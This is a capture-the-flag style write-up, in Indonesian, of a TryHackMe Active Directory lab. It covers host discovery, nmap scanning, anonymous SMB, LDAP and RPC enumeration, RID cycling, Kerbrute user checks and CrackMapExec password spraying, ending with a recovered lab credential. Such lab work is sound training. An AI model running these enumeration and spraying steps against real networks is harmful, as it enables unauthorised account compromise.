

# Try Hack Me - Active Directory Lab Writeup

**Target IP:** `10.211.11.10`

---

## 1. Introduction

Pada lab ini, dilakukan proses **enumerasi** secara mendalam terhadap environment **Active Directory**. Tujuannya adalah untuk mengidentifikasi informasi krusial seperti domain name, user account, share SMB yang tersedia, serta mencari kemungkinan untuk mendapatkan kredensial yang valid.

Untuk terhubung ke jaringan lab, digunakan koneksi **VPN dari TryHackMe**.

### Connecting to VPN
Setelah mengunduh file konfigurasi `.ovpn`, koneksi VPN dijalankan menggunakan perintah berikut:

```bash
sudo openvpn user-vpn-config.ovpn
```

Jika koneksi berhasil, sistem akan mendapatkan alamat IP akses ke subnet jaringan lab.

---

## 2. Mapping The Network

### Host Discovery
Langkah pertama adalah mencari host yang aktif pada subnet jaringan lab. Tool yang digunakan adalah **fping**.

```bash
fping -agq 10.211.11.0/24
```

**Hasil Scan:**
```
10.211.11.10
10.211.11.20
10.211.11.250
```

**Analisis:**
- Host `10.211.11.250` merupakan VPN server, sehingga tidak perlu dilakukan enumerasi lebih lanjut.
- Target utama yang akan dianalisis adalah:
  - `10.211.11.10`
  - `10.211.11.20`

Untuk mempermudah proses scanning berikutnya, kedua host disimpan ke dalam file.

```bash
echo -e "10.211.11.10\n10.211.11.20" > hosts.txt
```

---

## 3. Network Scanning

Selanjutnya dilakukan **port scanning** untuk mengidentifikasi service yang berjalan pada kedua target. Tool yang digunakan adalah **Nmap**.

```bash
nmap -p 88,135,139,389,445 -sV -sC -iL hosts.txt
```

### Hasil Scan pada 10.211.11.10

| PORT  | STATE | SERVICE      |
|-------|-------|--------------|
| 88/tcp| open  | kerberos-sec |
| 135/tcp| open | msrpc        |
| 139/tcp| open | netbios-ssn  |
| 389/tcp| open | ldap         |
| 445/tcp| open | microsoft-ds |

**Informasi Tambahan:**
- **Domain:** `tryhackme.loc`
- **FQDN:** `DC.tryhackme.loc`
- **OS:** Windows Server 2019 Datacenter

**Analisis:**
Service yang terdeteksi merupakan service khas **Active Directory**, seperti:
- **Kerberos** (88)
- **LDAP** (389)
- **SMB** (445)

Hal ini mengindikasikan bahwa `10.211.11.10` adalah **Domain Controller**.

---

## 4. SMB Enumeration

Setelah mengidentifikasi Domain Controller, tahap berikutnya adalah melakukan enumerasi terhadap service SMB.

### Listing SMB Shares
Digunakan beberapa tools untuk melihat daftar share yang tersedia.

**Menggunakan `smbclient`:**
```bash
smbclient -L 10.211.11.10 -N
```

**Menggunakan `smbmap`:**
```bash
smbmap -H 10.211.11.10
```

**Menggunakan Nmap Script:**
```bash
nmap -p445 --script smb-enum-shares 10.211.11.10
```

**Daftar Share yang Ditemukan:**
- `ADMIN$`
- `C$`
- `IPC$`
- `NETLOGON`
- `SYSVOL`
- `SharedFiles`
- `UserBackups`

### Accessing SMB Share
Dari hasil enumerasi, diketahui bahwa share **`SharedFiles`** memiliki akses read secara anonymous (tanpa password).

```bash
smbclient //10.211.11.10/SharedFiles -N
```

Di dalam shell SMB:
```bash
smb: \> ls
smb: \> get Mouse_and_Malware.txt
```

File tersebut berhasil didownload ke sistem lokal.

Selain itu, pada share **`UserBackups`**, ditemukan flag:
> `THM{88_SMB_88}`

---

## 5. LDAP Enumeration

Selanjutnya dilakukan enumerasi melalui service LDAP.

### Anonymous LDAP Bind
Melakukan koneksi dasar untuk mendapatkan informasi naming context.

```bash
ldapsearch -x -H ldap://10.211.11.10 -s base
```

**Output Penting:**
```
rootDomainNamingContext: dc=tryhackme,dc=loc
```
Informasi ini digunakan untuk basis query LDAP selanjutnya.

### Enumerating Users
Mencari objek bertipe *person* untuk mendapatkan daftar pengguna.

```bash
ldapsearch -x -H ldap://10.211.11.10 -b "dc=tryhackme,dc=loc" "(objectClass=person)"
```

Perintah ini menampilkan informasi detail user, seperti:
- Username
- Display Name
- Group Membership

---

## 6. Domain Enumeration

Selain melalui LDAP, enumerasi user juga dapat dilakukan menggunakan tools khusus Windows.

### Using Enum4linux-ng
Tool ini otomatis mengumpulkan berbagai informasi domain.

```bash
enum4linux-ng -A 10.211.11.10 -oA results
```

**Informasi yang didapat:**
- User domain
- Group
- Share SMB
- Password policy

**Contoh user yang ditemukan:**
- `rduke`
- `katie.thomas`
- `svc-admin`

### RPC Enumeration
Menggunakan `rpcclient` untuk berinteraksi langsung dengan service RPC.

```bash
rpcclient -U "" 10.211.11.10 -N
```

Di dalam `rpcclient` prompt:
```bash
rpcclient $> enumdomusers
```

**Output:**
```
user:[rduke]
user:[katie.thomas]
user:[svc-admin]
```

### RID Cycling
Teknik enumerasi user dengan mencoba menebak Relative ID (RID).

```bash
for i in $(seq 500 2000); do
    echo "queryuser $i" | rpcclient -U "" -N 10.211.11.10 2>/dev/null | grep "User Name"
done
```

Teknik ini akan menampilkan user yang valid jika RID tersebut terdaftar.

---

## 7. Kerberos User Enumeration

Untuk mengkonfirmasi validitas user yang telah ditemukan, digunakan tool **Kerbrute**.

```bash
kerbrute userenum --dc 10.211.11.10 -d tryhackme.loc users.txt
```

**Contoh Output:**
```text
VALID USERNAME: rduke
VALID USERNAME: katie.thomas
VALID USERNAME: svc-admin
```
Hal ini mengonfirmasi bahwa user tersebut benar-benar ada di dalam domain.

---

## 8. Password Policy Enumeration

Sebelum melakukan brute force, sangat penting untuk mengetahui kebijakan password domain agar tidak terkunci (lockout).

**Menggunakan `rpcclient`:**
```bash
rpcclient -U "" 10.211.11.10 -N
rpcclient $> getdompwinfo
```

**Alternatif menggunakan CrackMapExec:**
```bash
crackmapexec smb 10.211.11.10 --pass-pol
```

**Hasil Policy:**
- **Minimum password length:** 7 characters
- **Lockout duration:** 2 minutes
- **Password complexity:** Enabled

---

## 9. Password Spraying

Berdasarkan password policy, dilakukan teknik **password spraying** (mencoba satu password ke banyak akun) untuk menghindari lockout.

Daftar password (`passwords.txt`):
```text
Password!
Password1
Password1!
P@ssword
Pa55word1
```

**Eksekusi menggunakan CrackMapExec:**
```bash
crackmapexec smb 10.211.11.20 -u users.txt -p passwords.txt
```

**Hasil:**
```text
[+] rduke:Password1!
```
Berhasil ditemukan kredensial yang valid.

---

## 10. Valid Credentials
<img width="720" height="168" alt="image" src="https://github.com/user-attachments/assets/fa01638b-7539-4f44-88dc-a8d834a22d1c" />


Berikut adalah kredensial yang berhasil didapatkan:

| Username | Password    |
|----------|-------------|
| `rduke`  | `Password1!` |

Kredensial ini dapat digunakan untuk akses lebih lanjut terhadap sistem domain.

---

## Kesimpulan

Dari proses enumerasi yang dilakukan pada environment Active Directory lab ini, berhasil diperoleh informasi dan akses sebagai berikut:

1.  **Domain Name:** `tryhackme.loc`
2.  **Domain Controller:** `10.211.11.10`
3.  **User Domain:** Berhasil mengidentifikasi beberapa user domain (`rduke`, `katie.thomas`, `svc-admin`).
4.  **Password Policy:** Berhasil mengidentifikasi kebijakan keamanan password domain.
5.  **Valid Credential:** Melalui teknik password spraying, ditemukan akun valid:
    - `rduke` : `Password1!`

Kredensial ini selanjutnya dapat digunakan untuk tahap **post-exploitation** atau **privilege escalation**.

***
